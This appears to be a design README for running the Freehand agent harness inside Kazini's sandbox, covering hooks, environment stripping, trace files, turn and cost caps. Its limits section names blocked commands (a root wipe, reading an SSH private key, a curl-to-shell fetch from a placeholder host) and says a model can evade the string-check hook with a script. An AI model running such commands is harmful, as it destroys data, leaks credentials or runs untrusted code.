# Handsfree (second execution harness)

Handsfree runs an agent's task on [Freehand](https://github.com/microsoft/FreeHand), an open-source agent harness
(MIT, alpha), inside the same ephemeral workspace, tool bridge, memory guard, approval pause, metering and agent trail
as the OpenCode harness (ARCHITECTURE 33). OpenCode stays the default. "Handsfree" is the name shown in Kazini; Freehand
is a Microsoft open-source project, Kazini is not affiliated with or endorsed by Microsoft, and the licence text is in
THIRD_PARTY_NOTICES.md.

Pinned source: `microsoft/FreeHand` at commit `1ac2ba45d915e765b5ad701dcc50dddd1ba31b7d` (package `freehand-ai` 0.1.3,
2026-12-07). Everything below marked **observed** was run against that commit here (installed into a virtualenv, driven
with `freehand -p - --json` against a scripted model service); everything marked **read** comes from its source or docs
only; nothing was run against a real model.

## What the real repository does, and where it differs from the brief

| Topic | Brief | Real Freehand at the pinned commit |
|---|---|---|
| Install | `uv tool install --python 3.12 git+...` | Package is `freehand-ai`, `requires-python >=3.10`; installed with Python 3.13 here (**observed**). The image pins the commit (see infra/docker). |
| Headless run | `freehand -p "<task>"` | Works; `-p -` reads the task from stdin and `--json` prints one JSON event per line: `session`, `model_call`, `tool_start`, `tool_end`, `text`, `result` (`status`, `summary`, `usage` with tokens and `cost_usd`) (**observed**). |
| Messages API path | base URL without `/v1` | Correct for `provider: "anthropic"`: the SDK posts to `{api_base}/v1/messages` (**observed** on the mock). The `gateway` config key routes by model name; Kazini sets `provider` explicitly instead, so the API is chosen by env, not by the model's name. |
| Does our LiteLLM serve Messages for `claude-sonnet-5-5`? | confirm | **Not confirmable here** (no LiteLLM or key in the sandbox). LiteLLM documents `/v1/messages`; `infra/litellm/config.yaml` maps `claude-sonnet-5-5` to `anthropic/claude-sonnet-5-5`. `HANDSFREE_PROVIDER` is `auto` (default), `anthropic` or `openai-chat`. `auto` probes `POST {base}/v1/messages` once per process with an empty body: any answer except 404/405 counts as served (cheap, spends no tokens), otherwise it uses `openai-chat`. `scripts/verify-handsfree-litellm.mjs` makes a real call per path and fails loudly. |
| Hooks | `pre_bash` etc. in `config.json` | Correct: `hooks` in the user `config.json`, each entry a shell command string or `{command, timeout_s}`; the event on stdin is `{"event":"pre_bash","session":id,"cwd":...,"command":"..."}` (**observed**). A non-zero exit blocks the command and stderr goes to the model (**observed**: `bash: blocked by hook: <stderr>`). **`cwd` in the event was `/app` (a default), not the real working directory**, so Kazini's hook does not trust it. |
| `max_turns` | a config key | It is a **session** `config.json` key only. `max_turns` in the user `config.json` has no effect: with `max_turns: 2` the run made 4 model calls (**observed**), and `max_turns` is not in `session.USER_SETTINGS` (**read**). `-p` offers no flag for it. Kazini therefore counts `model_call` events itself and kills the process group at the limit. |
| `bash_timeout_s` | a config key | In `USER_SETTINGS`, so the user `config.json` works (**read**). |
| Cost cap | none | `max_cost_usd` exists in the session config (**read**) but, like `max_turns`, cannot be set for a `-p` run. The per-run LiteLLM virtual key is the real cap. |
| Budget error from the gateway | clean status | HTTP 400 `Budget has been exceeded` ends the run with `result.status: "error"` and the message in `summary` (**observed**). Kazini maps that text to the `stopped: budget` run status. A 429 also ends the run immediately when retries are 0 (**observed**). |
| `shell_environment_policy` | `{"ignore_default_excludes": false}` strips `*KEY*`,`*SECRET*`,`*TOKEN*` | True, but only a deny-list by name. Kazini uses `inherit: "core"` as well, which keeps only HOME, PATH, LANG, TMPDIR, TERM, USER, TZ, `FREEHAND_HOME` and `FREEHAND_SESSION`; with it, the model service key and a `SOME_TOKEN` variable were absent from the command environment (**observed**). Commands run through `bash -lc`, so a login shell can add variables from the machine's profile files; in the container there are none. |
| MCP | `mcp_servers` exposes remember/recall to the model | **Different.** Freehand gives the model one tool, `bash`. `mcp_servers` are not model tools: the model reaches them with the command `freehand mcp call <server> <tool> '<json>'` (**observed**: with a server configured the first request still carried only the `bash` tool, and a call to an MCP tool name was answered "unknown tool"). Kazini's bridge is therefore used through that command, and the `pre_bash` hook explicitly allows `freehand mcp call kazini ...` and nothing else of `freehand`. The HTTP client works with Kazini's bridge unchanged. |
| Folder trust | workdir untrusted | True in headless runs: a folder is untrusted unless `projects` in config.json says otherwise, and an `AGENTS.md` in the working directory was **not** sent to the model (**observed**). But `$FREEHAND_HOME/AGENTS.md` **is** sent (**observed**), so Kazini uses that per-run file (deleted with the run) for the agent's instructions. |
| No persistence mode | disable Freehand's persistence | **There is none.** Freehand always writes `$FREEHAND_HOME/sessions/<id>/` (transcript, logs, prompt) and `$FREEHAND_HOME/trace/<id>/` (**observed**). Kazini points `FREEHAND_HOME` at a per-run directory inside the ephemeral workspace and deletes it with the run. Snapshots/undo are interactive features (**read**). |
| Telemetry and updates | disable them | No telemetry in the CLI (docs/security.md, and the only network calls in the source are to the model service, MCP servers, `models --sync` and `update`, **read**). Update checks exist only in the desktop app. `freehand update` is a command, never automatic. The egress allow-list blocks anything else anyway. |
| Calltrace | outside directories the model can read | `Trace` writes `$FREEHAND_HOME/trace/<id>/{blobs,requests}.jsonl`, a *sibling* of `sessions/`, not a protected location (**observed**). The model's bash runs as the same user and could read it. Kazini exports it to the agent trail after the run and deletes it; the isolation of the model from it is the container/uid boundary, not Freehand. |
| Compaction | enable fallback compaction | `compaction` is a user-config key (`enabled`, thresholds) (**read**); Kazini enables it as a safety net (below). |
| `max_turns` default | | 1000 headless (**read**). |

## How Kazini runs it

See `services/runtime/src/handsfree/` (mirrors `services/runtime/src/opencode/`):

- `config.ts` builds `config.json` and the per-run `AGENTS.md` from env; nothing secret is written to a file except the
  per-run bridge credential in the `mcp_servers` header (loopback only, dies with the run). The LiteLLM key travels only in
  the process environment under the name `KZ_HF_LLM_KEY`.
- `policy.ts` is the command policy the `pre_bash` hook asks (via `bin/handsfree-hook.mjs` and a loopback policy server).
- `runner.ts` drives the run; `process.ts` spawns it (own process group, wall-clock kill).
- The runner enforces `max_turns` and the wall clock itself; the LiteLLM virtual key (`max_budget`) is the hard cost cap.

## Honest limits

Freehand has no sandbox. The `pre_bash` policy is a heuristic string check on the command text: it stops the obvious
(`rm -rf /`, `cat ~/.ssh/id_rsa`, `curl evil | sh`, reading `$FREEHAND_HOME`) and routes the rest to approval, but a
determined model can write a script and run it. The enforced boundary is the container: non-root, read-only root
filesystem, no capabilities, ephemeral workspace, and a network that can only reach LiteLLM, the Kazini API/bridge and an
egress proxy with an allow-list (docs/NETWORK-POLICY.md).
